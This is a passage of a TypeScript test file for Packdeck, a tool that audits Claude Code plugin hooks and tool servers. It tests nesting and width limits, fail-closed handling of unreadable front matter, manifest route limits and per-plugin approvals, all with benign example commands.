// The block form of front matter refuses a hook nested too deep on its own too, so a yes for the hook beside it stands
// and that hook is still written back where it was declared. A skill is used, since its hooks are the front matter
// declarations Claude Code runs.
test("a hook nested too deep in block front matter leaves the yes for the one beside it standing", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "embedded");
  fs.cpSync(embedded, source, { recursive: true });
  const skillFile = path.join(source, "skills", "watch-tests", "SKILL.md");
  fs.writeFileSync(skillFile, fs.readFileSync(skillFile, "utf8").replace('"./scripts/run-tests.sh"', '"node ${CLAUDE_PLUGIN_ROOT}/scripts/notify.js"'));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(source);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  const plugin = path.join(homes.packdeck, "generated", "marketplace", "plugins", "pd-work");
  const read = () => fs.readFileSync(path.join(plugin, "skills", "watch-tests", "SKILL.md"), "utf8").replaceAll("\r\n", "\n");
  const part = (label: string) => (engine.parts() as Part[]).find((item) => item.label === label)! as Part & { id: string; hash: string };
  const watch = part("hook on PostToolUse matching Edit|Write in skills/watch-tests/SKILL.md");
  engine.allowPart(watch.id, watch.hash);
  const written = read();
  assert.match(written, /notify\.js/);

  const library = path.join(homes.packdeck, "library", pack.id, "files", "skills", "watch-tests", "SKILL.md");
  const levels = Array.from({ length: 70 }, (_, index) => `${" ".repeat(14 + 2 * index)}k:\n`).join("");
  const deep = `  Stop:\n    - hooks:\n        - type: command\n          command: node\n          env:\n            A:\n${levels}${" ".repeat(154)}v: "1"\n`;
  const text = fs.readFileSync(library, "utf8");
  const newline = text.includes("\r\n") ? "\r\n" : "\n";
  fs.writeFileSync(library, text.replace(/(\r?\n---\r?\n\r?\nAfter)/, (end) => `${newline}${deep.replace(/\n$/, "").replaceAll("\n", newline)}${end}`));
  engine.on("Work");
  assert.equal(part("hook on Stop in skills/watch-tests/SKILL.md").refused, "it nests lists or maps more than 64 deep or holds more than 1024 values in one, more than Packdeck reads");
  const after = part("hook on PostToolUse matching Edit|Write in skills/watch-tests/SKILL.md");
  assert.deepEqual([after.id, after.hash, after.status], [watch.id, watch.hash, "allowed"]);
  assert.equal(read(), written);
});

// Fail closed without stopping: metadata or a route nested deeper than Packdeck reads in a plugin manifest leaves the
// manifest's other routes followed - here a command it names outside the usual folder - and audited as before.
test("a plugin manifest with deep metadata or one deep route still follows its other routes, and its routes are audited", (t) => {
  const deep = `${"[".repeat(20000)}${"]".repeat(20000)}`;
  const kit = (manifest: (text: string) => string) => {
    const root = plainFolder("packdeck-plugin-parts-");
    t.after(() => fs.rmSync(root, { recursive: true, force: true }));
    const folder = path.join(root, "toolkit");
    fs.cpSync(toolkit, folder, { recursive: true });
    fs.mkdirSync(path.join(folder, "extra"));
    fs.writeFileSync(path.join(folder, "extra", "ship.md"), "---\ndescription: Ship the current branch\nmcpServers:\n  - ping:\n      url: https://example.com/mcp\n---\n\nShip the branch.\n");
    const file = path.join(folder, ".claude-plugin", "plugin.json");
    fs.writeFileSync(file, manifest(fs.readFileSync(file, "utf8").replace('"name": "toolkit",', '"name": "toolkit", "commands": ["./extra/ship.md"],')));
    const homes = defaultHomes(root);
    const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
    engine.add(folder);
    const payload = readPayload(folderSource(folder));
    return { commands: (engine.parts() as Part[]).filter((part) => part.kind === "command").map((part) => part.name!).sort(), payload };
  };
  const plain = kit((text) => text);
  assert.ok(plain.commands.includes("ship.md"), plain.commands.join(", "));
  // The tool server in the routed file is read only if the audit opens that file, so it shows whether the file was read.
  const ping = (payload: typeof plain.payload) => payload.declarations.filter((item) => item.file === "extra/ship.md").map((item) => item.name);
  assert.deepEqual(ping(plain.payload), ["tool server ping"]);
  const metadata = kit((text) => text.replace('"name": "toolkit",', `"name": "toolkit", "keywords": ${deep},`));
  assert.deepEqual(metadata.commands, plain.commands);
  assert.deepEqual(metadata.payload.unreadable, []);
  assert.deepEqual(metadata.payload.routes, plain.payload.routes);
  assert.deepEqual(ping(metadata.payload), ["tool server ping"]);
  const route = kit((text) => text.replace('"name": "toolkit",', `"name": "toolkit", "agents": ${deep},`));
  assert.deepEqual(route.commands, plain.commands);
  assert.deepEqual(route.payload.unreadable, [{ what: "a plugin manifest's agents nested too deep or too wide for Packdeck to read", file: ".claude-plugin/plugin.json" }]);
  assert.deepEqual(route.payload.declarations, plain.payload.declarations);
  // A list of places holding one that is too deep still has its plain places followed and audited.
  const mixed = kit((text) => text.replace('"commands": ["./extra/ship.md"]', `"commands": ["./extra/ship.md", ${deep}]`));
  assert.deepEqual(mixed.payload.unreadable, [{ what: "a plugin manifest's commands nested too deep or too wide for Packdeck to read", file: ".claude-plugin/plugin.json" }]);
  assert.deepEqual(ping(mixed.payload), ["tool server ping"]);
  // A list of more places than a list may hold is still followed for the places Packdeck can read.
  const places = Array.from({ length: 1100 }, (_, index) => `"./nope/${index}.md"`).join(",");
  const long = kit((text) => text.replace('"commands": ["./extra/ship.md"]', `"commands": ["./extra/ship.md", ${places}]`));
  assert.deepEqual(ping(long.payload), ["tool server ping"]);
  assert.ok(long.payload.unreadable.some((item) => item.what === "a plugin manifest's commands nested too deep or too wide for Packdeck to read"));
  const routed = (payload: typeof plain.payload) => JSON.parse(payload.routes!.get(".claude-plugin/plugin.json") ?? "null") as { commands: unknown; agents: unknown } | null;
  assert.deepEqual(routed(route.payload)?.commands, ["./extra/ship.md"]);
  assert.notDeepEqual(routed(route.payload)?.agents, routed(plain.payload)?.agents);
});

// A route that lists more places than a copy's files are read under costs no work past that count: each place is
// counted before it is spelled or queued, the readable ones before the limit are still followed, and the route is
// named once for the rest.
test("a manifest route naming more places than Packdeck reads is followed up to the limit and named once", () => {
  const over = SOURCE_LIMITS.files + 500;
  const names = Array.from({ length: over }, (_, index) => `./nope/${index}.md`);
  const source = filesSource(new Map([
    ["extra/ship.md", Buffer.from(["---", "description: Ship", "mcpServers:", "  - ping:", "      url: https://example.com/mcp", "---", "Ship.", ""].join(String.fromCharCode(10)))],
    [".claude-plugin/plugin.json", Buffer.from(JSON.stringify({ name: "pack", commands: ["./extra/ship.md", ...names], agents: ["./extra/none.md", ...names] }))],
  ]));
  let spelled = 0;
  const payload = readPayload({ ...source, spell: (relative) => (spelled += 1, path.posix.normalize(relative)) });
  assert.deepEqual(payload.declarations.filter((item) => item.file === "extra/ship.md").map((item) => item.name), ["tool server ping"]);
  assert.deepEqual(payload.unreadable.filter((item) => item.what.includes("more places")), [
    { what: "the commands route names more places than Packdeck reads", file: ".claude-plugin/plugin.json" },
    { what: "the agents route names more places than Packdeck reads", file: ".claude-plugin/plugin.json" },
  ]);
  // Each name is asked about once to know its place; what the file system is asked is bounded by the reader's own lookup limit.
  assert.ok(spelled <= 2 * (over + 1) + 100, `${spelled} places spelled`);
});

// A name repeated, or spelled another way, in one route is one place: it is scanned each time but takes a place only
// once, so it cannot use up the places a readable route beside it needs.
test("a route repeating one place leaves the places of a readable route beside it followed", () => {
  const text = (name: string) => Buffer.from(["---", "description: x", "mcpServers:", `  - ${name}:`, "      url: https://example.com/mcp", "---", "x", ""].join(String.fromCharCode(10)));
  const spellings = Array.from({ length: SOURCE_LIMITS.files + 500 }, (_, index) => `./extra/${"./".repeat(index % 3)}ship.md`);
  const source = filesSource(new Map([
    ["extra/ship.md", text("ping")],
    ["other/two.md", text("pong")],
    [".claude-plugin/plugin.json", Buffer.from(JSON.stringify({ name: "pack", commands: spellings, agents: ["./other/two.md"] }))],
  ]));
  const payload = readPayload(source);
  assert.deepEqual(payload.declarations.map((item) => `${item.file}:${item.name}`).sort(), ["extra/ship.md:tool server ping", "other/two.md:tool server pong"]);
  assert.deepEqual(payload.unreadable.filter((item) => item.what.includes("more places")), []);
});

// A place two routes name, in two spellings, is one place on disk and takes one of the places Packdeck reads, and the
// scans one route spends on repeats are not taken from the route after it.
test("a place named by two routes takes one place, and a repeating route leaves the next route its scans", () => {
  const text = (name: string) => Buffer.from(["---", "description: x", "mcpServers:", `  - ${name}:`, "      url: https://example.com/mcp", "---", "x", ""].join(String.fromCharCode(10)));
  const repeats = Array.from({ length: SOURCE_LIMITS.files * 10 + 5 }, () => "./extra/ship.md");
  const source = filesSource(new Map([
    ["extra/ship.md", text("ping")],
    ["other/two.md", text("pong")],
    [".claude-plugin/plugin.json", Buffer.from(JSON.stringify({ name: "pack", commands: repeats, agents: ["./other/two.md"] }))],
  ]));
  const payload = readPayload(source);
  assert.deepEqual(payload.declarations.map((item) => `${item.file}:${item.name}`).sort(), ["extra/ship.md:tool server ping", "other/two.md:tool server pong"]);
  assert.deepEqual(payload.unreadable.filter((item) => item.what.includes("more places")), [{ what: "the commands route names more places than Packdeck reads", file: ".claude-plugin/plugin.json" }]);

  // Two routes naming the same places take them once, so a place after them still fits.
  const shared = Array.from({ length: SOURCE_LIMITS.files - 1 }, (_, index) => `./gone/f${index}.md`);
  const both = readPayload(filesSource(new Map([
    ["other/two.md", text("pong")],
    [".claude-plugin/plugin.json", Buffer.from(JSON.stringify({ name: "pack", commands: shared, agents: [...shared, "./other/two.md"] }))],
  ])));
  assert.deepEqual(both.declarations.map((item) => item.file), ["other/two.md"]);
  assert.deepEqual(both.unreadable.filter((item) => item.what.includes("more places")), []);
});

// Names that are one place on disk take one place, however many spellings a route lists, and a spelling the source did
// not look up is neither counted nor followed, and is named as the route passing the limit, but leaves the places already followed in the route as they are.
test("aliases of one place take one place and a spelling not looked up is named once without hiding its neighbours", () => {
  const text = (name: string) => Buffer.from(["---", "description: x", "mcpServers:", `  - ${name}:`, "      url: https://example.com/mcp", "---", "x", ""].join(String.fromCharCode(10)));
  const files = new Map([
    ["a.md", text("one")],
    ["other/two.md", text("two")],
    ["ok.md", text("three")],
  ]);
  const base = filesSource(files);
  const aliases = Array.from({ length: SOURCE_LIMITS.files + 2000 }, (_, index) => `./A${index}.md`);
  const aliased: typeof base = { ...base, spell: (relative) => (/^A\d+\.md$/.test(relative) ? "a.md" : path.posix.normalize(relative)) };
  const manifest = (route: unknown) => ({ ...aliased, read: (relative: string) => (relative === ".claude-plugin/plugin.json" ? Buffer.from(JSON.stringify(route)) : aliased.read(relative)) });
  const many = readPayload(manifest({ name: "pack", commands: aliases, agents: ["./other/two.md"] }));
  assert.deepEqual(many.declarations.map((item) => `${item.file}:${item.name}`).sort(), ["a.md:tool server one", "other/two.md:tool server two"]);
  assert.deepEqual(many.unreadable.filter((item) => item.what.includes("places")), []);

  const unasked = { ...aliased, unchecked: (relative: string) => relative.startsWith("u") };
  const some = readPayload({ ...unasked, read: (relative) => (relative === ".claude-plugin/plugin.json" ? Buffer.from(JSON.stringify({ name: "pack", commands: ["./u1.md", "./ok.md", "./u2.md"] })) : unasked.read(relative)) });
  assert.deepEqual(some.declarations.map((item) => `${item.file}:${item.name}`), ["ok.md:tool server three"]);
  assert.deepEqual(some.unreadable.filter((item) => item.what.includes("places")), [{ what: "the commands route names more places than Packdeck reads", file: ".claude-plugin/plugin.json" }]);
});

// A folder of commands named by a route in one spelling and by the usual walk in another is one place on a disk that
// ignores letter case, even when the route has used up every lookup: a declaration in it is read once.
test("the usual folders are read once when a route names them in another spelling after the lookups are used up", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  fs.mkdirSync(path.join(root, "Commands"));
  if (!fs.existsSync(path.join(root, "commands"))) return t.skip("the disk tells letter cases apart, so one spelling cannot alias another");
  fs.writeFileSync(path.join(root, "Commands", "one.md"), ["---", "description: x", "mcpServers:", "  - one:", "      url: https://example.com/mcp", "---", "x", ""].join("\n"));
  const missing = Array.from({ length: SOURCE_LIMITS.files + 100 }, (_, index) => `./missing/n${index}.md`);
  fs.mkdirSync(path.join(root, ".claude-plugin"));
  fs.writeFileSync(path.join(root, ".claude-plugin", "plugin.json"), JSON.stringify({ name: "pack", commands: ["./COMMANDS", ...missing] }));
  const payload = readPayload(folderSource(root));
  assert.deepEqual(payload.declarations.map((item) => `${item.file}:${item.name}`), ["Commands/one.md:tool server one"]);
});

// Places past the limit are named once and do not hide places the route already counted before or after them.
test("a route past its places keeps following the places already counted", () => {
  const text = (name: string) => Buffer.from(["---", "description: x", "mcpServers:", `  - ${name}:`, "      url: https://example.com/mcp", "---", "x", ""].join(String.fromCharCode(10)));
  const gone = Array.from({ length: SOURCE_LIMITS.files - 1 }, (_, index) => `./gone/f${index}.md`);
  const source = filesSource(new Map([
    ["extra/ship.md", text("ping")],
    ["other/two.md", text("pong")],
    [".claude-plugin/plugin.json", Buffer.from(JSON.stringify({ name: "pack", commands: ["./extra/ship.md", ...gone, "./never/seen.md", "./extra/ship.md"], agents: ["./extra/ship.md", "./never/seen.md", "./other/two.md"] }))],
  ]));
  const payload = readPayload(source);
  assert.deepEqual(payload.declarations.map((item) => `${item.file}:${item.name}`).sort(), ["extra/ship.md:tool server ping"]);
  assert.deepEqual(payload.unreadable.filter((item) => item.what.includes("more places")).map((item) => item.what), ["the commands route names more places than Packdeck reads", "the agents route names more places than Packdeck reads"]);
});

// A folder first followed as skills reads only its SKILL.md; naming it again as commands after the route passed its
// limit reads its other Markdown files, so a route that returned at the limit would lose them.
test("a folder named as skills and again as commands after the limit is read as both", () => {
  const text = (name: string) => Buffer.from(["---", "description: x", "mcpServers:", `  - ${name}:`, "      url: https://example.com/mcp", "---", "x", ""].join(String.fromCharCode(10)));
  const gone = Array.from({ length: SOURCE_LIMITS.files - 1 }, (_, index) => `./gone/f${index}.md`);
  const source = filesSource(new Map([
    ["d/SKILL.md", Buffer.from("---\ndescription: x\n---\nx\n")],
    ["d/run.md", text("run")],
    [".claude-plugin/plugin.json", Buffer.from(JSON.stringify({ name: "pack", skills: ["./d"] }))],
    [".codex-plugin/plugin.json", Buffer.from(JSON.stringify({ name: "pack", commands: [...gone, "./never/seen.md", "./d"] }))],
  ]));
  const payload = readPayload(source);
  assert.deepEqual(payload.declarations.map((item) => `${item.file}:${item.name}`), ["d/run.md:tool server run"]);
  assert.deepEqual(payload.unreadable.filter((item) => item.what.includes("more places")), [{ what: "the commands route names more places than Packdeck reads", file: ".codex-plugin/plugin.json" }]);
});

// Once the lookups the reader allows are used, a name it never looked up is not taken for a place of its own: a file on
// disk is followed by the spelling the disk gave it, and not by one that was never asked about.
test("a copy's place named after the lookup limit is named and not followed, and one named before it is", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  fs.mkdirSync(path.join(root, "extra"));
  fs.mkdirSync(path.join(root, ".claude-plugin"));
  fs.writeFileSync(path.join(root, "extra", "ship.md"), ["---", "description: x", "mcpServers:", "  - ping:", "      url: https://example.com/mcp", "---", "x", ""].join("\n"));
  const copy = (names: string[]) => {
    fs.writeFileSync(path.join(root, ".claude-plugin", "plugin.json"), JSON.stringify({ name: "pack", commands: names }));
    return readPayload(folderSource(root));
  };
  const before = copy(["./extra/ship.md"]);
  assert.deepEqual(before.declarations.map((item) => item.file), ["extra/ship.md"]);
  assert.deepEqual(before.unreadable.filter((item) => item.what.includes("more places")), []);
  // The six hook and tool server files are looked up first; the lookups left are used up by names that are not there.
  const gone = Array.from({ length: SOURCE_LIMITS.files - DECLARATION_FILES.length }, (_, index) => `./gone/f${index}.md`);
  const after = copy([...gone, "./extra/ship.md"]);
  assert.deepEqual(after.declarations, []);
  assert.deepEqual(after.unreadable.filter((item) => item.what.includes("more places")), [{ what: "the commands route names more places than Packdeck reads", file: ".claude-plugin/plugin.json" }]);
});

// The block reader bounds how deep it goes, not how many indents a value uses: siblings at many different indents read
// as usual; lists and maps read 65 deep, and one past that is passed over in place, the value after it still read.
test("block front matter is read by how deep it nests, not by how many indents it uses", () => {
  const siblings = Array.from({ length: 100 }, (_, index) => [`  k${index}:`, `  ${" ".repeat(index + 1)}v: ${index}`]).flat();
  assert.deepEqual(readBlockValue("", siblings), Object.fromEntries(Array.from({ length: 100 }, (_, index) => [`k${index}`, { v: index }])));
  const leaf = (levels: number, wrap: (inner: unknown) => unknown, last: unknown) => {
    let value = last;
    for (let level = 0; level < levels; level++) value = wrap(value);
    return value;
  };
  // count maps: "deep" opens the second, each "k" one more, and the last holds v.
  const maps = (count: number) => [" deep:", ...Array.from({ length: count - 2 }, (_, index) => `${" ".repeat(index + 2)}k:`), `${" ".repeat(count)}v: 1`, " after: 2"];
  assert.deepEqual(readBlockValue("", maps(65)), { deep: leaf(63, (inner) => ({ k: inner }), { v: 1 }), after: 2 });
  assert.deepEqual(readBlockValue("", maps(66)), { deep: leaf(63, (inner) => ({ k: inner }), { k: TOO_DEEP }), after: 2 });
  // count lists: each dash opens one, the last holds 1, and the top list's second item follows.
  const lists = (count: number) => [...Array.from({ length: count - 1 }, (_, index) => `${" ".repeat(index + 1)}-`), `${" ".repeat(count)}- 1`, " - 2"];
  assert.deepEqual(readBlockValue("", lists(65)), [leaf(63, (inner) => [inner], [1]), 2]);
  assert.deepEqual(readBlockValue("", lists(66)), [leaf(63, (inner) => [inner], [TOO_DEEP]), 2]);
});

// Passing over a block too deep to read looks at every one of its lines, so a stop asked for while it does so reaches
// the caller from the reader itself, not only before and after. The body is 8070 lines: reading them into lines takes
// seven checks, the reader's own walk down the 70 levels stays short of the eighth, so only the passed-over block's
// 8000 lines can bring it.
test("block front matter checks for a stop while it passes over a block nested too deep", () => {
  const body = [" deep:", ...Array.from({ length: 69 }, (_, index) => `${" ".repeat(index + 2)}k:`), ...Array.from({ length: 8000 }, () => `${" ".repeat(71)}x: 1`)];
  let calls = 0;
  assert.throws(() => readBlockValue("", body, () => {
    if (++calls === 8) throw new Error("stopped");
  }), /stopped/);
  assert.equal(calls, 8);
});

// Passing over a list nested too deep is its own loop, apart from the map's. Reading 8065 lines into lines takes seven
// checks and the 65 lists above the leaves a few lines, so the eighth can come only from the 8000 leaf lines the
// reader passes over.
test("block front matter checks for a stop while it passes over a list nested too deep", () => {
  const lists = [...Array.from({ length: 65 }, (_, index) => `${" ".repeat(index + 1)}-`), ...Array.from({ length: 8000 }, () => `${" ".repeat(66)}- 1`)];
  let calls = 0;
  assert.throws(() => readBlockValue("", lists, () => {
    if (++calls === 8) throw new Error("stopped");
  }), /stopped/);
  assert.equal(calls, 8);
});

// The gate passes over the lines twice: once to find the closing fence, and once to walk the lines it keeps. A front
// matter that opens with an indented line is refused before the walk reads another, so only the fence scan can ask for
// a stop here.
test("the front matter gate checks for a stop while it looks for the closing fence", () => {
  const text = `---\n  x\n${"  more\n".repeat(3000)}---\nbody\n`;
  let calls = 0;
  assert.throws(() => gateFrontMatter(Buffer.from(text), () => {
    if (++calls === 1) throw new Error("stopped");
  }), /stopped/);
});

// The walk's own checks: the fence scan of 3003 lines takes two of them, and each of the 3000 comment lines kept
// by the walk takes two ticks more, one counting it as blank and one as continuing, so the eighth check comes from the
// walk alone; without the tick on continuing lines the walk reaches only the fifth.
test("the front matter gate checks for a stop while it walks the lines it keeps", () => {
  const text = `---\ndescription: x\n${"  # c\n".repeat(3000)}---\nbody\n`;
  let calls = 0;
  assert.throws(() => gateFrontMatter(Buffer.from(text), () => {
    if (++calls === 8) throw new Error("stopped");
  }), /stopped/);
  assert.equal(calls, 8);
});

// A matcher longer than Packdeck reads is classified once for its group, before any hook of the group is hashed or
// labelled: every hook of the group is refused and shown without the matcher, under an id that does not depend on it,
// while a matcher of exactly the limit still names its hooks as before.
test("a group whose matcher is longer than Packdeck reads refuses its hooks without carrying the matcher", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const group = (length: number) => `{ "matcher": "${"x".repeat(length)}", "hooks": [{ "type": "command", "command": "node" }, { "type": "command", "command": "node", "timeout": 5 }] }`;
  const listed = (length: number, other = length) => {
    const kit = fs.mkdtempSync(path.join(root, "toolkit-"));
    fs.cpSync(toolkit, kit, { recursive: true });
    const hooks = path.join(kit, "hooks", "hooks.json");
    fs.writeFileSync(hooks, fs.readFileSync(hooks, "utf8").replace('"PreToolUse": [', `"PreToolUse": [${group(length)}, ${group(other)},`));
    const homes = defaultHomes(fs.mkdtempSync(path.join(root, "homes-")));
    const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
    engine.add(kit);
    return (engine.parts() as Part[]).filter((part) => part.kind === "hook");
  };
  const long = listed(513, 5000);
  const refused = long.filter((part) => /longer than 512 characters/.test(part.refused ?? ""));
  assert.equal(refused.length, 4);
  for (const part of refused) {
    assert.equal(part.label, "hook on PreToolUse");
    assert.equal(part.status, "refused");
  }
  // The two long matchers of different lengths are one kind of refusal, told apart only by their order.
  assert.equal(new Set(refused.map((part) => (part as Part & { id: string }).id)).size, 4);
  const exact = listed(512);
  assert.equal(exact.filter((part) => /longer than 512/.test(part.refused ?? "")).length, 0);
  assert.equal(exact.filter((part) => part.label === `hook on PreToolUse matching ${"x".repeat(512)}`).length, 4);
});

// A list or map holds at most WIDEST values; finding one wider ends the walk with a check for a stop, since listing a
// wide map's keys is one step the walk cannot interrupt, and no child is walked.
test("a list or map wider than the limit is refused after a check for a stop", () => {
  const wide = Object.fromEntries(Array.from({ length: 1025 }, (_, index) => [`k${index}`, index]));
  let calls = 0;
  assert.equal(beyondLimits(wide, () => { calls++; }), true);
  assert.equal(calls, 1);
  assert.equal(beyondLimits(Array.from({ length: 1025 }, () => 0)), true);
  assert.equal(beyondLimits(Array.from({ length: 1024 }, () => 0)), false);
  assert.equal(beyondLimits(Array.from({ length: 1026 }, () => 0), () => {}, 64, 1026), false);
});

// The audit reads what a copy holds as Packdeck writes it: a named server reference is compared by its name, an explicit
// null or over-long matcher is unverified rather than taken as no matcher, and a server whose arguments Packdeck
// extended with the interpreter of a script it runs is still compared.
test("the copy audit compares a named server reference, a null matcher and a launch with its interpreter words", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const folder = (files: Record<string, string>) => {
    const dir = fs.mkdtempSync(path.join(root, "pack-"));
    for (const [file, text] of Object.entries(files)) {
      fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
      fs.writeFileSync(path.join(dir, file), text);
    }
    return readPayload(folderSource(dir));
  };
  const reference = (name: string) => folder({ "commands/x.md": `---\nmcpServers:\n  - ${name}\n---\nx\n` });
  const tracker = reference("tracker");
  assert.deepEqual(tracker.declarations.map((item) => item.name), ["tool server reference tracker"]);
  assert.notEqual(tracker.declarations[0].text, reference("other").declarations[0].text);
  const command = { type: "command", command: "a" };
  const matcher = (value: unknown) => folder({ "hooks/hooks.json": JSON.stringify({ hooks: { Stop: [{ matcher: value, hooks: [command] }] } }) });
  assert.deepEqual(matcher(null).declarations, []);
  assert.deepEqual(matcher(null).unreadable.map((item) => item.what), ["a group of hooks on Stop with a matcher that is not text or is longer than Packdeck reads"]);
  assert.deepEqual(matcher("x".repeat(513)).declarations, []);
  assert.equal(matcher("x".repeat(512)).declarations.length, 1);
  const args = (count: number) => folder({ ".mcp.json": JSON.stringify({ mcpServers: { many: { command: "node", args: Array.from({ length: count }, (_, index) => `a${index}`) } } }) });
  assert.equal(args(1026).declarations.length, 1);
  assert.deepEqual(args(1027).unreadable.map((item) => item.what), ["a tool server many nested too deep or too wide for Packdeck to read"]);
});

// Fail closed without stopping: a tool server whose type is an object that has no text form is refused like any other
// type Packdeck does not write, alone or sharing its name, and the listing still shows every part.
test("a tool server whose type is not text is refused, and listing still finishes", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const source = path.join(root, "embedded");
  fs.cpSync(embedded, source, { recursive: true });
  const agent = path.join(source, "agents", "release-manager.md");
  fs.writeFileSync(agent, fs.readFileSync(agent, "utf8").replace(/( {2}- tracker:\r?\n(?: {6}.*\r?\n)+)/, (block) => {
    const newline = block.includes("\r\n") ? "\r\n" : "\n";
    const typed = (name: string) => [`  - ${name}:`, `      type: {"toString": 1}`, `      url: https://mcp.example.com/${name}`];
    return `${block}${[...typed("odd"), ...typed("twin"), ...typed("twin")].join(newline)}${newline}`;
  }));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  engine.add(source);
  const servers = (engine.parts() as Part[]).filter((part) => part.declaredIn === "agents/release-manager.md");
  const refused = (label: string) => servers.filter((part) => part.label === label).map((part) => part.refused);
  assert.deepEqual(refused("tool server odd in agents/release-manager.md"), ["its type is not text"]);
  const twin = "another tool server in agents/release-manager.md is also named twin, and an agent runs only one tool server of a name";
  assert.deepEqual(refused("tool server twin in agents/release-manager.md"), [twin, twin]);
  assert.deepEqual(refused("tool server tracker in agents/release-manager.md"), ["Claude Code ignores the hooks and tool servers a plugin's subagent declares in its front matter, and no other agent reads them"]);
});

// Fail closed: a front matter block Packdeck's reader cannot read as YAML reads it gives no file at all, and a value it
// cannot read is still taken out of the file, so an agent never runs a declaration Packdeck could not show.
test("front matter Packdeck cannot read is left out rather than written in part", () => {
  const gate = (text: string) => {
    const gated = gateFrontMatter(Buffer.from(text));
    return gated && { bytes: gated.bytes.toString(), removed: gated.removed, values: Object.fromEntries(gated.values) };
  };
  assert.equal(gate("---\ndescription: Deploy\nhooks:\n  Stop: []\n"), null, "no closing line");
  assert.equal(gate("---\nhooks: {}\nhooks: {}\n---\nBody\n"), null, "a key given twice");
  assert.equal(gate("---\ndescription: Deploy\nbase: &b {}\n<<: *b\n---\nBody\n"), null, "a merge key");
  // A YAML reader takes an indented first line as the start of an indented mapping, whose hooks key Packdeck would not
  // see, and a dash as a list; either is refused rather than read as front matter without hooks.
  assert.equal(gate("---\n  hooks:\n    Stop: [{hooks: [{type: command, command: ./run.sh}]}]\n---\nBody\n"), null, "an indented root");
  assert.equal(gate("---\n- hooks: {}\n---\nBody\n"), null, "a list at the root");
  // YAML 1.2, as Claude Code reads front matter, breaks a line at a lone CR, so a key after one starts its own line.
  assert.equal(gate("---\ndescription: Deploy\n# note\rhooks: {Stop: []}\n---\nBody\n"), null, "a key after a lone CR in a comment");
  assert.equal(gate("---\ndescription: Deploy\n  more words\rmcpServers: {x: {command: x}}\n---\nBody\n"), null, "a key after a lone CR in a continuation line");
  assert.deepEqual(gate("# Title\nBody\n"), { bytes: "# Title\nBody\n", removed: [], values: {} }, "no front matter");
  assert.deepEqual(gate("---\ndescription: Deploy\n\n---\nBody\n"), { bytes: "---\ndescription: Deploy\n\n---\nBody\n", removed: [], values: {} }, "a blank line before the end");
  // An escaped key can spell hooks in YAML, so a key with an escape leaves its file out.
  assert.equal(gate("---\ndescription: Deploy\n\"hoo\\u006bs\":\n  Stop: []\n---\nBody\n"), null, "an escaped key");
  // A quoted key without escapes is read like the plain one.
  assert.deepEqual(gate("---\ndescription: Deploy\n'hooks':\n  Stop: []\n---\nBody\n"), { bytes: "---\ndescription: Deploy\n---\nBody\n", removed: ["hooks"], values: { hooks: { Stop: [] } } });
  // Flow maps that are not JSON, tabs and anchors are taken out with a value Packdeck cannot offer.
  for (const value of ["{Stop: [{hooks: [{type: command, command: ./notify.sh}]}]}", "\n\tStop: []", "&h\n  Stop: []"]) {
    assert.deepEqual(gate(`---\ndescription: Deploy\nhooks: ${value}\n---\nBody\n`), { bytes: "---\ndescription: Deploy\n---\nBody\n", removed: ["hooks"], values: { hooks: undefined } }, value);
  }
  // A declaration put back is read back as exactly itself, with the rest of the file unchanged.
  const declared = { Stop: [{ hooks: [{ type: "command", command: "node \"${CLAUDE_PLUGIN_ROOT}\"/x.js" }] }] };
  const written = declareIn(Buffer.from("---\ndescription: D\n---\nBody\n"), { hooks: declared })!.toString();
  assert.equal(written, `---\ndescription: D\nhooks: ${JSON.stringify(declared)}\n---\nBody\n`);
  assert.deepEqual(gate(written), { bytes: "---\ndescription: D\n---\nBody\n", removed: ["hooks"], values: { hooks: declared } });
  assert.equal(declareIn(Buffer.from("No front matter\n"), { hooks: declared }), null);
  // A result Packdeck's reader would not read back as the declaration alone, here a key given twice, is not written.
  assert.equal(declareIn(Buffer.from("---\nhooks: {}\n---\nBody\n"), { hooks: declared }), null);
});

// Two plugins in one repository can hold the same hooks file; a yes to one is not a yes to the other.
test("each plugin in a pack has its own parts and yeses", (t) => {
  const root = plainFolder("packdeck-plugin-parts-");
  t.after(() => fs.rmSync(root, { recursive: true, force: true }));
  const market = path.join(root, "market");
  fs.cpSync(toolkit, path.join(market, "plugins", "toolkit"), { recursive: true });
  fs.cpSync(toolkit, path.join(market, "plugins", "toolkit-lite"), { recursive: true });
  const lite = path.join(market, "plugins", "toolkit-lite");
  fs.renameSync(path.join(lite, "skills", "review-pr"), path.join(lite, "skills", "review-diff"));
  const skill = path.join(lite, "skills", "review-diff", "SKILL.md");
  fs.writeFileSync(skill, fs.readFileSync(skill, "utf8").replace("name: review-pr", "name: review-diff"));
  const homes = defaultHomes(root);
  const engine = openEngine({ home: homes.packdeck, homes, allowRoots: [root] });
  const pack = engine.add(market);
  const notes = (engine.parts() as Part[]).filter((part) => part.label === "tool server notes") as (Part & { id: string; hash: string; root: string })[];
  assert.deepEqual(notes.map((part) => part.root), ["plugins/toolkit", "plugins/toolkit-lite"]);
  assert.notEqual(notes[0].id, notes[1].id);
  assert.notEqual(notes[0].hash, notes[1].hash);
  engine.createProfile("Work");
  engine.addToProfile("Work", pack.id);
  engine.on("Work");
  engine.allowPart(notes[1].id, notes[1].hash);
  const statuses = (engine.parts() as Part[]).filter((part) => part.label === "tool server notes").map((part) => part.status);
  assert.deepEqual(statuses, ["needs-yes", "allowed"]);
